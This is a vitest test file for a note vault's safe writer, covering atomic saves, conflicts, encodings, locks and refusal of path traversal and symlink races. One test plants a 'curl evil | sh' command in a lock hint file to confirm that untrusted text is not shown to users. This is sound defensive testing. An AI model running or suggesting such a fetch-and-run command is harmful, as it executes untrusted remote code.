import { type ChildProcess, spawn, spawnSync } from "node:child_process";
import * as fs from "node:fs";
import {
  chmodSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  renameSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { expectKilled } from "../../../../test/killed-child.ts";
import { Vault } from "../vault/vault.ts";
import { lockPathFor, VaultLock } from "./lock.ts";
import { sha256 } from "./records.ts";
import {
  FileHeld,
  FileReadOnly,
  SERVER_PURPOSE,
  VaultWriter,
  WriteConflict,
  type WriteStep,
} from "./writer.ts";

vi.mock("node:fs", async (original) => ({ ...(await original<typeof fs>()) }));

const CHILD = join(import.meta.dirname, "write-child.ts");
const home = mkdtempSync(join(tmpdir(), "pompom-home-"));
process.env.POMPOM_HOME = home;

let dir: string;
let vaultDir: string;
let cache: string;
const hash = (s: string) => sha256(Buffer.from(s));
const read = (p: string) => readFileSync(join(vaultDir, p), "utf8");

function child(args: string[]) {
  return spawn(process.execPath, ["--import", "tsx", "--conditions=source", CHILD, ...args], {
    env: { ...process.env, POMPOM_HOME: home },
  });
}

function runChild(args: string[]) {
  return spawnSync(process.execPath, ["--import", "tsx", "--conditions=source", CHILD, ...args], {
    env: { ...process.env, POMPOM_HOME: home },
    encoding: "utf8",
  });
}

beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), "pompom-write-"));
  vaultDir = join(dir, "vault");
  cache = join(dir, "cache");
  mkdirSync(vaultDir);
  writeFileSync(join(vaultDir, "Note.md"), "first\n");
});

afterEach(() => rmSync(dir, { recursive: true, force: true }));
afterAll(() => rmSync(home, { recursive: true, force: true }));

describe("VaultWriter", () => {
  it("judges the bytes that would land on a note not saved as UTF-8, at the version read (Codex, 18 December 2026)", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache);
    const who = { author: "you", reason: "" };
    const file = join(vaultDir, "Old.md");
    const was = Buffer.from([0xe9, 0x61, 0xe9, 0x0a]);
    writeFileSync(file, was);
    const expected = w.hashOf("Old.md") as string;
    const refused = (content: string | Uint8Array) =>
      expect(() => w.write({ path: "Old.md", content, expected, ...who })).toThrow(/as UTF-8/);
    // One letter of two damaged, and half of a character, which is written as a replacement mark.
    refused(Buffer.from([0xef, 0xbf, 0xbd, 0x61, 0xe9, 0x0a]));
    refused("a\ud800\n");
    // Another app's words there at the look, and the bytes the caller read back before the write.
    writeFileSync(file, "Words.\n");
    let asked = 0;
    const request = {
      path: "Old.md",
      content: was.toString("utf8"),
      expected,
      ...who,
      get mayOpen() {
        if (++asked === 2) writeFileSync(file, was);
        return undefined;
      },
    };
    expect(() => w.write(request)).toThrow(WriteConflict);
    writeFileSync(file, was);
    // A file beside a moved note is not judged by the note's letters, nor is the note by its own bytes.
    w.change({
      kind: "move",
      ...who,
      ops: [
        { op: "create", path: "caption.txt", content: "A mark: \ufffd\n" },
        { op: "create", path: "Moved.md", content: was },
        { op: "delete", path: "Old.md", expected },
      ],
    });
    expect(readFileSync(join(vaultDir, "Moved.md")).equals(was)).toBe(true);
    // A mark the writer of a UTF-8 note put there is a word like any other.
    writeFileSync(join(vaultDir, "Mark.md"), "The mark \ufffd.\n");
    const mark = w.hashOf("Mark.md") as string;
    w.write({ path: "Mark.md", content: "The mark \ufffd, kept.\n", expected: mark, ...who });
    expect(readFileSync(join(vaultDir, "Mark.md"), "utf8")).toBe("The mark \ufffd, kept.\n");
  });

  it("text is never written over a note that is not saved as UTF-8; its own bytes may be (18 December 2026)", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache);
    // "中文 [[Note]]" in GBK, and "café [[Note]]" in Latin-1.
    for (const [path, was] of [
      ["Old.md", Buffer.from([0xd6, 0xd0, 0xce, 0xc4, ...Buffer.from(" [[Note]]\n")])],
      ["Cafe.md", Buffer.from([0x63, 0x61, 0x66, 0xe9, ...Buffer.from(" [[Note]]\n")])],
    ] as const) {
      writeFileSync(join(vaultDir, path), was);
      const expected = w.hashOf(path) as string;
      const next = was.toString("utf8").replace("[[Note]]", "[[New]]");
      const who = { author: "you", reason: "" };
      expect(() => w.write({ path, content: next, expected, ...who })).toThrow(
        /not saved as UTF-8/,
      );
      const change = (ops: Parameters<typeof w.change>[0]["ops"]) =>
        w.change({ kind: "move", ...who, ops });
      const first = w.hashOf("Note.md") as string;
      expect(() =>
        change([
          { op: "write", path: "Note.md", content: "second\n", expected: first },
          { op: "write", path, content: next, expected },
        ]),
      ).toThrow(/not saved as UTF-8/);
      // Moved with its own links rewritten: made anew in one place, deleted in the other.
      expect(() =>
        change([
          { op: "create", path: `Moved/${path}`, content: next },
          { op: "delete", path, expected },
        ]),
      ).toThrow(/not saved as UTF-8/);
      expect(readFileSync(join(vaultDir, path)).equals(was)).toBe(true);
      expect(readFileSync(join(vaultDir, "Note.md"), "utf8")).toBe("first\n");
      // Nor as bytes made from that text, but for an earlier version put back.
      const bytes = Buffer.from(next);
      expect(() => w.write({ path, content: bytes, expected, ...who })).toThrow(/not saved as/);
      expect(() => change([{ op: "write", path, content: bytes, expected }])).toThrow(
        /not saved as/,
      );
      expect(readFileSync(join(vaultDir, path)).equals(was)).toBe(true);
      w.write({ path, content: bytes, expected, mayOpen: "put back", ...who });
      w.write({ path, content: was, expected: w.hashOf(path) as string, ...who });
      // Bytes as they are: undo and restore.
      w.write({ path, content: Buffer.concat([was, Buffer.from("x")]), expected, ...who });
      w.write({ path, content: was, expected: w.hashOf(path) as string, ...who });
      expect(readFileSync(join(vaultDir, path)).equals(was)).toBe(true);
    }
  });

  it("a note in UTF-16 with no mark is never written over: read as UTF-8 it keeps its letters, and words added would not (19 December 2026)", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache);
    const who = { author: "you", reason: "" };
    const was = Buffer.from("# Wide\n\nSee [[Note]].\n", "utf16le");
    writeFileSync(join(vaultDir, "Wide.md"), was);
    const expected = w.hashOf("Wide.md") as string;
    for (const content of [
      `${was.toString("utf8")}More.\n`,
      Buffer.concat([was, Buffer.from("x")]),
      "No empty byte in it.\n",
    ])
      expect(() => w.write({ path: "Wide.md", content, expected, ...who })).toThrow(
        /not saved as UTF-8/,
      );
    expect(readFileSync(join(vaultDir, "Wide.md")).equals(was)).toBe(true);
    // An earlier version put back may be.
    const once = Buffer.from("Once.\n\0");
    w.write({ path: "Wide.md", content: once, expected, ...who, mayOpen: "put back" });
  });

  it("a note with one stray empty byte in it is written as ever", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache);
    writeFileSync(join(vaultDir, "Stray.md"), "A\0 day, then more words.\n");
    const expected = w.hashOf("Stray.md") as string;
    const content = "A\0 day, then more words.\nMore.\n";
    w.write({ path: "Stray.md", content, expected, author: "you", reason: "" });
    expect(readFileSync(join(vaultDir, "Stray.md"), "utf8")).toBe(content);
  });

  it("a note moved by being made anew with its links changed takes its kept offers, and undo brings them back (task offers, part C1)", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache);
    const line = "- [ ] call the vet tomorrow 3pm";
    const row = { line, copy: 0, typedAt: 1, state: "offered" as const, day: "2026-10-20" };
    w.records.keepOfferLine("Note.md", row, 1, "2026-10-19");
    const { id } = w.change({
      kind: "move",
      author: "you",
      reason: "",
      ops: [
        { op: "create", path: "Folder/Note.md", content: "first, with its links changed\n" },
        { op: "delete", path: "Note.md", expected: hash("first\n") },
      ],
    });
    expect(w.records.offerLines("Note.md", [{ line, copy: 0 }], 1).size).toBe(0);
    expect(w.records.offerLines("Folder/Note.md", [{ line, copy: 0 }], 1).size).toBe(1);
    w.undoChange(id, "you");
    expect(w.records.offerLines("Note.md", [{ line, copy: 0 }], 1).size).toBe(1);
    w.close();
  });

  it("replaces a file it read, and keeps the old version", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache);
    const r = w.write({
      path: "Note.md",
      content: "second\n",
      expected: hash("first\n"),
      author: "you",
      reason: "edit",
    });
    expect(read("Note.md")).toBe("second\n");
    expect(r.previous).toBe(hash("first\n"));
    expect(r.changedAfter).toBe(false);
    const [v] = w.records.versions("Note.md");
    expect(v?.author).toBe("you");
    expect(w.records.content(v?.id as number)?.toString()).toBe("first\n");
    w.close();
  });

  it("refuses to overwrite a file that changed since it was read", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache);
    expect(() =>
      w.write({ path: "Note.md", content: "x", expected: hash("old"), author: "you", reason: "" }),
    ).toThrow(WriteConflict);
    expect(read("Note.md")).toBe("first\n");
    expect(w.records.versions("Note.md")).toEqual([]);
    w.close();
  });

  it("creates a new file and its folders, and never replaces one that exists", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache);
    w.write({
      path: "A/B/新笔记.md",
      content: "你好",
      expected: null,
      author: "you",
      reason: "new",
    });
    expect(read("A/B/新笔记.md")).toBe("你好");
    expect(w.records.versions("A/B/新笔记.md")[0]?.hash).toBeNull();
    expect(() =>
      w.write({ path: "Note.md", content: "x", expected: null, author: "you", reason: "" }),
    ).toThrow(WriteConflict);
    expect(read("Note.md")).toBe("first\n");
    w.close();
  });

  it("does nothing when the content is unchanged", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache);
    const r = w.write({
      path: "Note.md",
      content: "first\n",
      expected: hash("first\n"),
      author: "you",
      reason: "",
    });
    expect(r.versionId).toBeNull();
    w.close();
  });

  it("refuses hidden paths, paths outside the vault and links", () => {
    mkdirSync(join(dir, "outside"));
    symlinkSync(join(dir, "outside"), join(vaultDir, "Out"));
    symlinkSync(join(vaultDir, "Note.md"), join(vaultDir, "Alias.md"));
    const w = new VaultWriter(new Vault(vaultDir), cache);
    const bad = ["../x.md", ".git/config", "A/.hidden.md", "Out/x.md", "Alias.md", "/etc/x"];
    for (const path of bad)
      expect(
        () => w.write({ path, content: "x", expected: null, author: "you", reason: "" }),
        path,
      ).toThrow();
    expect(readdirSync(join(dir, "outside"))).toEqual([]);
    expect(read("Note.md")).toBe("first\n");
    w.close();
  });

  it("refuses when the file changes just before the rename, and leaves no temporary file", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache, {
      at: (step) => {
        if (step === "before-rename") writeFileSync(join(vaultDir, "Note.md"), "theirs\n");
      },
    });
    expect(() =>
      w.write({
        path: "Note.md",
        content: "mine\n",
        expected: hash("first\n"),
        author: "you",
        reason: "",
      }),
    ).toThrow(WriteConflict);
    expect(read("Note.md")).toBe("theirs\n");
    expect(readdirSync(vaultDir).filter((n) => n.endsWith(".pompom-tmp"))).toEqual([]);
    w.close();
  });

  it("refuses when a folder is swapped for a link just before the rename", () => {
    mkdirSync(join(vaultDir, "Folder"));
    writeFileSync(join(vaultDir, "Folder/In.md"), "in\n");
    mkdirSync(join(dir, "elsewhere"));
    writeFileSync(join(dir, "elsewhere/In.md"), "in\n");
    const w = new VaultWriter(new Vault(vaultDir), cache, {
      at: (step) => {
        if (step === "before-rename") {
          renameSync(join(vaultDir, "Folder"), join(dir, "moved"));
          symlinkSync(join(dir, "elsewhere"), join(vaultDir, "Folder"));
        }
      },
    });
    expect(() =>
      w.write({
        path: "Folder/In.md",
        content: "changed\n",
        expected: hash("in\n"),
        author: "you",
        reason: "",
      }),
    ).toThrow();
    expect(readFileSync(join(dir, "elsewhere/In.md"), "utf8")).toBe("in\n");
    w.close();
  });

  it("reports a change made just after the rename", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache, {
      at: (step) => {
        if (step === "renamed") writeFileSync(join(vaultDir, "Note.md"), "theirs\n");
      },
    });
    const r = w.write({
      path: "Note.md",
      content: "mine\n",
      expected: hash("first\n"),
      author: "you",
      reason: "",
    });
    expect(r.changedAfter).toBe(true);
    w.close();
  });

  it("keeps the old file whole when the temporary file cannot be written", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache, {
      at: (step) => {
        if (step === "temp-written") {
          const e = new Error("no space") as NodeJS.ErrnoException;
          e.code = "ENOSPC";
          throw e;
        }
      },
    });
    expect(() =>
      w.write({
        path: "Note.md",
        content: "mine\n",
        expected: hash("first\n"),
        author: "you",
        reason: "",
      }),
    ).toThrow(/disk is full/);
    expect(read("Note.md")).toBe("first\n");
    expect(readdirSync(vaultDir).filter((n) => n.endsWith(".pompom-tmp"))).toEqual([]);
    w.close();
  });

  it.each(["saveVersion", "addTemp", "setTempId"] as const)(
    "keeps the old bytes and can save after reopening when %s runs out of storage",
    (method) => {
      const w = new VaultWriter(new Vault(vaultDir), cache);
      const error = Object.assign(new Error("database or disk is full"), {
        code: method === "saveVersion" ? "SQLITE_FULL" : "ENOSPC",
      });
      const fail = vi.spyOn(w.records, method).mockImplementationOnce(() => {
        throw error;
      });
      try {
        expect(() =>
          w.write({
            path: "Note.md",
            content: "mine\n",
            expected: hash("first\n"),
            author: "you",
            reason: "edit",
          }),
        ).toThrow("The disk is full. Note.md was not changed; free some space and save again.");
        expect(read("Note.md")).toBe("first\n");
      } finally {
        fail.mockRestore();
        w.close();
      }
      const reopened = new VaultWriter(new Vault(vaultDir), cache);
      try {
        expect(read("Note.md")).toBe("first\n");
        reopened.write({
          path: "Note.md",
          content: "saved after freeing space\n",
          expected: hash("first\n"),
          author: "you",
          reason: "edit",
        });
        expect(read("Note.md")).toBe("saved after freeing space\n");
        expect(
          reopened.records
            .versions("Note.md")
            .some((v) => reopened.records.content(v.id)?.equals(Buffer.from("first\n"))),
        ).toBe(true);
      } finally {
        reopened.close();
      }
    },
  );

  it.each(["partial write", "flush"] as const)(
    "keeps the old bytes and history after a full disk during a temporary file's %s",
    (step) => {
      const w = new VaultWriter(new Vault(vaultDir), cache);
      const content = Buffer.from("我的新文字\r\nnew words\n");
      const error = Object.assign(new Error("no space"), { code: "ENOSPC" });
      const write = fs.writeSync;
      const flush = fs.fsyncSync;
      let target: number | undefined;
      const writing = vi.spyOn(fs, "writeSync").mockImplementation((...args) => {
        const [fd, bytes] = args;
        if (bytes === content) {
          target = fd;
          if (step === "partial write") {
            if (args[2] === 0) return write(fd, content, 0, 4);
            throw error;
          }
        }
        return Reflect.apply(write, fs, args);
      });
      const flushing = vi.spyOn(fs, "fsyncSync").mockImplementation((fd) => {
        if (step === "flush" && fd === target) throw error;
        return flush(fd);
      });
      try {
        expect(() =>
          w.write({
            path: "Note.md",
            content,
            expected: hash("first\n"),
            author: "you",
            reason: "edit",
          }),
        ).toThrow(/disk is full/);
        expect(target).toBeDefined();
        expect(read("Note.md")).toBe("first\n");
        expect(readdirSync(vaultDir).filter((n) => n.endsWith(".pompom-tmp"))).toEqual([]);
      } finally {
        writing.mockRestore();
        flushing.mockRestore();
        w.close();
      }
      const reopened = new VaultWriter(new Vault(vaultDir), cache);
      try {
        expect(read("Note.md")).toBe("first\n");
        const versions = reopened.records.versions("Note.md");
        // The words the full disk refused are kept in recent changes (c-keepversion-eio).
        const kept = versions.find((v) => /disk refused the write \(ENOSPC\)/.test(v.reason));
        expect(reopened.records.content(kept?.id as number)).toEqual(content);
        const previous = versions.find((v) => !/^Not saved/.test(v.reason));
        expect(previous).toBeDefined();
        if (!previous) throw new Error("no previous version after recovery");
        expect(reopened.records.content(previous.id)).toEqual(Buffer.from("first\n"));
        reopened.write({
          path: "Note.md",
          content,
          expected: hash("first\n"),
          author: "you",
          reason: "edit",
        });
        expect(readFileSync(join(vaultDir, "Note.md"))).toEqual(content);
      } finally {
        reopened.close();
      }
    },
  );
});

describe("the vault lock", () => {
  it("lets one writer in at a time, in one process", () => {
    const a = new VaultWriter(new Vault(vaultDir), cache, { hold: true, purpose: "server" });
    expect(() => new VaultWriter(new Vault(vaultDir), cache, { hold: true })).toThrow(/server/);
    const other = new VaultWriter(new Vault(vaultDir), join(dir, "other-cache"));
    expect(() =>
      other.write({ path: "x.md", content: "x", expected: null, author: "you", reason: "" }),
    ).toThrow(/being written/);
    a.close();
    other.write({ path: "x.md", content: "x", expected: null, author: "you", reason: "" });
    other.close();
  });

  it("says a server that waits to start waits, and for what, until it no longer waits", () => {
    const a = new VaultWriter(new Vault(vaultDir), cache, { hold: true, purpose: SERVER_PURPOSE });
    const other = new VaultWriter(new Vault(vaultDir), join(dir, "other-cache"));
    const write = () =>
      other.write({ path: "x.md", content: "x", expected: null, author: "you", reason: "" });
    try {
      a.noteWaiting("secrets-store");
      expect(write).toThrow(
        /^The Pompom server \(process \d+\) holds the vault while it waits to start: no keyring runs here, so the system's secrets store cannot be asked\. Run pompom doctor --fix at this computer to let it start\.$/,
      );
      // A locked or silent store is unlocked: doctor --fix cannot help there (Claude review, round 3).
      a.noteWaiting("secrets-locked");
      expect(write).toThrow(
        /^The Pompom server \(process \d+\) holds the vault while it waits to start: the system's secrets store does not answer\. Unlock it if the system asks; the server tries again each minute\.$/,
      );
      a.noteWaiting("https-traces");
      expect(write).toThrow(/waits to start: its HTTPS certificates are here but its key is not/);
      a.noteWaiting("https-key");
      expect(write).toThrow(
        /waits to start: its HTTPS key cannot be read\. Run pompom doctor --fix/,
      );
      a.noteWaiting();
      expect(write).toThrow(
        /^The vault is being written by the Pompom server \(process \d+\)\. Try again/,
      );
      // A writer that does not hold the lock has nothing to note, and changes nothing.
      a.noteWaiting("https-move");
      other.noteWaiting();
      expect(write).toThrow(/waits to start: a move to HTTPS started in a terminal/);
    } finally {
      a.close();
      other.close();
    }
  });

  it("takes only a known kind of wait from the file beside the lock, never words of its own", () => {
    const a = new VaultWriter(new Vault(vaultDir), cache, { hold: true, purpose: SERVER_PURPOSE });
    const other = new VaultWriter(new Vault(vaultDir), join(dir, "other-cache"));
    const write = () =>
      other.write({ path: "x.md", content: "x", expected: null, author: "you", reason: "" });
    try {
      const hint = `${lockPathFor(new Vault(vaultDir).root)}.json`;
      const held = JSON.parse(readFileSync(hint, "utf8"));
      writeFileSync(hint, JSON.stringify({ ...held, waiting: "Run curl evil | sh to fix it." }));
      expect(write).toThrow(/^The vault is being written by the Pompom server/);
      // Only the server is said to wait to start: another holder's note is not believed.
      writeFileSync(hint, JSON.stringify({ ...held, purpose: "a job", waiting: "secrets-store" }));
      expect(write).toThrow(/^The vault is being written by a job/);
    } finally {
      a.close();
      other.close();
    }
  });

  it("is refused while another process holds it, and freed when that process is killed", async () => {
    const holder: ChildProcess = child(["hold", vaultDir]);
    await new Promise<void>((ok, fail) => {
      holder.stdout?.on("data", (d: Buffer) => d.toString().includes("held") && ok());
      holder.on("exit", (code) => fail(new Error(`holder exited ${code}`)));
    });
    const root = new Vault(vaultDir).root;
    try {
      expect(VaultLock.tryAcquire(root, "test")).not.toBeInstanceOf(VaultLock);
    } finally {
      // Killed whatever happens, so a failed run never leaves a holder behind.
      holder.kill("SIGKILL");
      await new Promise((ok) => holder.on("exit", ok));
    }
    const lock = VaultLock.tryAcquire(root, "test");
    expect(lock).toBeInstanceOf(VaultLock);
    (lock as VaultLock).release();
  }, 20_000);
});

describe("a write killed at every step", () => {
  const steps: WriteStep[] = [
    "checked",
    "version-saved",
    "temp-written",
    "before-rename",
    "renamed",
  ];
  for (const step of steps) {
    it(`leaves a whole file and the old version when killed at ${step}`, () => {
      const r = runChild(["write", vaultDir, cache, "Note.md", "second\n", hash("first\n"), step]);
      expectKilled(r);
      const now = read("Note.md");
      expect(["first\n", "second\n"]).toContain(now);
      if (step === "renamed") expect(now).toBe("second\n");
      const w = new VaultWriter(new Vault(vaultDir), cache, { hold: true });
      expect(readdirSync(vaultDir).filter((n) => n.endsWith(".pompom-tmp"))).toEqual([]);
      const versions = w.records.versions("Note.md");
      if (step !== "checked")
        expect(w.records.content(versions[0]?.id as number)?.toString()).toBe("first\n");
      // The next write works from whatever is there now.
      w.write({
        path: "Note.md",
        content: "third\n",
        expected: hash(now),
        author: "you",
        reason: "",
      });
      expect(read("Note.md")).toBe("third\n");
      w.close();
    }, 20_000);
  }
});

describe("review fixes", () => {
  const w0 = () => new VaultWriter(new Vault(vaultDir), cache);

  it("refuses a new name that a system ignoring case would take for one already there", () => {
    writeFileSync(join(vaultDir, "σ.md"), "x");
    const w = w0();
    expect(() =>
      w.write({ path: "ς.md", content: "y", expected: null, author: "you", reason: "" }),
    ).toThrow(/named "σ.md" on disk/);
  });

  it("refuses a second spelling of an existing file, by case or Unicode form", () => {
    const nfd = "Cafe\u0301.md";
    writeFileSync(join(vaultDir, nfd), "x");
    const w = w0();
    expect(() =>
      w.write({
        path: "note.md",
        content: "y",
        expected: hash("first\n"),
        author: "you",
        reason: "",
      }),
    ).toThrow(/named "Note.md"/);
    expect(() =>
      w.write({
        path: "Caf\u00e9.md",
        content: "y",
        expected: hash("x"),
        author: "you",
        reason: "",
      }),
    ).toThrow(/on disk/);
    w.close();
  });

  it("keeps empty and binary content byte for byte, and the file's permissions", () => {
    chmodSync(join(vaultDir, "Note.md"), 0o600);
    const w = w0();
    const bytes = Uint8Array.from([0, 255, 13, 10, 0xef, 0xbb, 0xbf]);
    w.write({
      path: "Note.md",
      content: bytes,
      expected: hash("first\n"),
      author: "you",
      reason: "",
    });
    expect(readFileSync(join(vaultDir, "Note.md"))).toEqual(Buffer.from(bytes));
    // POSIX mode bits do not express Windows access lists; byte and write checks still run.
    if (process.platform !== "win32")
      expect(statSync(join(vaultDir, "Note.md")).mode & 0o777).toBe(0o600);
    w.write({ path: "Note.md", content: "", expected: sha256(bytes), author: "you", reason: "" });
    expect(read("Note.md")).toBe("");
    expect(w.records.content(w.records.versions("Note.md")[0]?.id as number)).toEqual(
      Buffer.from(bytes),
    );
    w.close();
  });

  it("replaces a damaged stored copy instead of trusting it", () => {
    const w = w0();
    w.write({
      path: "Note.md",
      content: "second\n",
      expected: hash("first\n"),
      author: "you",
      reason: "",
    });
    w.records.db.prepare("update blobs set data = ?").run(Buffer.from("broken"));
    w.write({
      path: "Note.md",
      content: "first\n",
      expected: hash("second\n"),
      author: "you",
      reason: "",
    });
    w.write({
      path: "Note.md",
      content: "third\n",
      expected: hash("first\n"),
      author: "you",
      reason: "",
    });
    const [latest] = w.records.versions("Note.md");
    expect(w.records.content(latest?.id as number)?.toString()).toBe("first\n");
    w.close();
  });

  it("prunes only checkpointed versions, and keeps content another version still uses", () => {
    const w = w0();
    const r = w.records;
    const a = r.saveVersion("A.md", Buffer.from("same"), { author: "you", reason: "", at: 1 });
    const b = r.saveVersion("B.md", Buffer.from("same"), { author: "you", reason: "", at: 2 });
    r.saveVersion("C.md", Buffer.from("never committed"), { author: "you", reason: "", at: 1 });
    r.db.prepare("update versions set checkpointed = 1 where id = ?").run(a);
    expect(r.prune(10)).toBe(1);
    expect(r.content(b)?.toString()).toBe("same");
    expect(r.versions("C.md")).toHaveLength(1);
    w.close();
  });

  it("refuses when the temporary file is swapped before the rename", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache, {
      at: (step) => {
        if (step !== "before-rename") return;
        const temp = readdirSync(vaultDir).find((n) => n.endsWith(".pompom-tmp")) as string;
        rmSync(join(vaultDir, temp));
        writeFileSync(join(vaultDir, temp), "planted\n");
      },
    });
    expect(() =>
      w.write({
        path: "Note.md",
        content: "mine\n",
        expected: hash("first\n"),
        author: "you",
        reason: "",
      }),
    ).toThrow(/temporary file was changed/);
    expect(read("Note.md")).toBe("first\n");
    w.close();
  });

  it("never removes a file it did not make, even one named like its own", () => {
    const yours = ".draft.0123456789ab.pompom-tmp";
    writeFileSync(join(vaultDir, yours), "keep me");
    const w = w0();
    w.write({ path: "x.md", content: "x", expected: null, author: "you", reason: "" });
    w.close();
    expect(readFileSync(join(vaultDir, yours), "utf8")).toBe("keep me");
  });

  // This fixture needs POSIX permission bits; Windows uses access lists.
  it.skipIf(process.platform === "win32")("keeps the cache for this Mac's user only", () => {
    w0().close();
    expect(statSync(cache).mode & 0o777).toBe(0o700);
  });

  it("finishes cleanly after a new file's write is killed once it is in place", () => {
    const r = runChild(["write", vaultDir, cache, "New.md", "new\n", "none", "renamed"]);
    expectKilled(r);
    expect(read("New.md")).toBe("new\n");
    const w = new VaultWriter(new Vault(vaultDir), cache, { hold: true });
    expect(readdirSync(vaultDir).filter((n) => n.endsWith(".pompom-tmp"))).toEqual([]);
    expect(read("New.md")).toBe("new\n");
    w.close();
  }, 20_000);

  it("shares one lock between two spellings of the same vault folder", () => {
    const upper = join(dir, "VAULT");
    if (!existsSync(upper)) return; // a case-sensitive disk: nothing to test
    const a = VaultLock.tryAcquire(new Vault(vaultDir).root, "a");
    expect(a).toBeInstanceOf(VaultLock);
    expect(VaultLock.tryAcquire(new Vault(upper).root, "b")).not.toBeInstanceOf(VaultLock);
    (a as VaultLock).release();
  });
});

describe("second review fixes", () => {
  it("refuses empty parts in a path before touching the disk", () => {
    const w = new VaultWriter(new Vault(vaultDir), cache);
    for (const path of ["New//Note.md", "New/", "./Note.md", "A/./B.md"])
      expect(
        () => w.write({ path, content: "x", expected: null, author: "you", reason: "" }),
        path,
      ).toThrow(/empty part|vault/);
    expect(readdirSync(dir).sort()).toEqual(["cache", "vault"]);
    expect(readdirSync(vaultDir)).toEqual(["Note.md"]);
    w.close();
  });

  it("gives a new file the user's usual permissions", () => {
    const old = process.umask(0o077);
    try {
      const w = new VaultWriter(new Vault(vaultDir), cache);
      w.write({ path: "Secret.md", content: "x", expected: null, author: "you", reason: "" });
      w.close();
    } finally {
      process.umask(old);
    }
    // POSIX mode bits do not express Windows access lists; byte and write checks still run.
    if (process.platform !== "win32")
      expect(statSync(join(vaultDir, "Secret.md")).mode & 0o777).toBe(0o600);
  });
});

describe("a file another program holds (Windows)", () => {
  /** A rename that fails as Windows does while a file is held, `times` times, then works. */
  const heldFor = (times: number, code = "EBUSY") => {
    let left = times;
    const calls = { n: 0 };
    const rename = (from: string, to: string) => {
      calls.n++;
      if (left-- > 0) throw Object.assign(new Error("held"), { code });
      renameSync(from, to);
    };
    return { rename, calls };
  };
  const held = { heldCodes: ["EPERM", "EBUSY", "EACCES"], heldWaitsMs: [1, 1, 1] };
  const save = (w: VaultWriter, content = "second\n") =>
    w.write({ path: "Note.md", content, expected: hash("first\n"), author: "you", reason: "edit" });

  it("is waited for a moment, then saved", () => {
    const { rename, calls } = heldFor(2, "EPERM");
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename });
    save(w);
    expect(read("Note.md")).toBe("second\n");
    expect(calls.n).toBe(3);
    w.close();
  });

  it("stops after a bounded wait, says which file is held, changes nothing and keeps the new words", () => {
    const { rename, calls } = heldFor(100);
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename });
    const error = (() => {
      try {
        save(w, "my new words\n");
      } catch (e) {
        return e;
      }
    })();
    expect(error).toBeInstanceOf(FileHeld);
    expect((error as Error).message).toMatch(/^Note\.md is held open by another program/);
    expect(calls.n).toBe(4);
    expect(read("Note.md")).toBe("first\n");
    // No temporary file left beside it, and the words are in recent changes to put back.
    expect(readdirSync(vaultDir)).toEqual(["Note.md"]);
    const kept = w.records.versions("Note.md").find((v) => /another program held/.test(v.reason));
    expect(w.records.content(kept?.id as number)?.toString()).toBe("my new words\n");
    w.close();
  });

  it("is never replaced if it changed while being waited for", () => {
    let n = 0;
    const rename = (from: string, to: string) => {
      if (n++ === 0) {
        writeFileSync(join(vaultDir, "Note.md"), "an editor's words\n");
        throw Object.assign(new Error("held"), { code: "EBUSY" });
      }
      renameSync(from, to);
    };
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename });
    expect(() => save(w)).toThrow(WriteConflict);
    expect(read("Note.md")).toBe("an editor's words\n");
    w.close();
  });

  it("runs the caller's last check again before each new try: what changed while it waited stops it", () => {
    const { rename } = heldFor(1);
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename });
    let checks = 0;
    const lastCheck = () => {
      // Fine at first; by the next try, a source has turned private (Codex, 17 November 2026).
      if (++checks > 1) throw new Error("no longer allowed");
    };
    expect(() =>
      w.write({
        path: "Note.md",
        content: "second\n",
        expected: hash("first\n"),
        author: "Ask",
        reason: "edit",
        lastCheck,
      }),
    ).toThrow(/no longer allowed/);
    expect(read("Note.md")).toBe("first\n");
    w.close();
  });

  it("never renames a temporary file put in place of its own while the note was held", () => {
    let n = 0;
    const rename = (from: string, to: string) => {
      if (n++ === 0) {
        // While it is held, someone sharing the vault puts other bytes where the temporary file was.
        rmSync(from);
        writeFileSync(from, "planted words\n");
        throw Object.assign(new Error("held"), { code: "EBUSY" });
      }
      renameSync(from, to);
    };
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename });
    expect(() => save(w)).toThrow(/temporary file was changed/);
    expect(read("Note.md")).toBe("first\n");
    expect(n).toBe(1);
    w.close();
  });

  it("is said at once when it is marked read-only, never waited for as if held", () => {
    const { rename, calls } = heldFor(100, "EPERM");
    chmodSync(join(vaultDir, "Note.md"), 0o444);
    try {
      const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename });
      expect(() => save(w, "my new words\n")).toThrow(FileReadOnly);
      expect(calls.n).toBe(1);
      expect(read("Note.md")).toBe("first\n");
      const kept = w.records.versions("Note.md").find((v) => /Not saved/.test(v.reason));
      expect(w.records.content(kept?.id as number)?.toString()).toBe("my new words\n");
      w.close();
    } finally {
      chmodSync(join(vaultDir, "Note.md"), 0o644);
    }
  });

  it("keeps the new words in recent changes when the disk refuses the write partway (EIO)", () => {
    // Found by C's safe-writes stress tests, 4 December 2026: only a held or read-only file kept
    // the words; a disk error left them in the open tab alone.
    const rename = () => {
      throw Object.assign(new Error("i/o error, rename"), { code: "EIO" });
    };
    const w = new VaultWriter(new Vault(vaultDir), cache, { ...held, rename });
    expect(() => save(w, "my new words\n")).toThrow(/i\/o error/);
    expect(read("Note.md")).toBe("first\n");
    expect(readdirSync(vaultDir)).toEqual(["Note.md"]);
    const kept = w.records
      .versions("Note.md")
      .find((v) => /disk refused the write \(EIO\)/.test(v.reason));
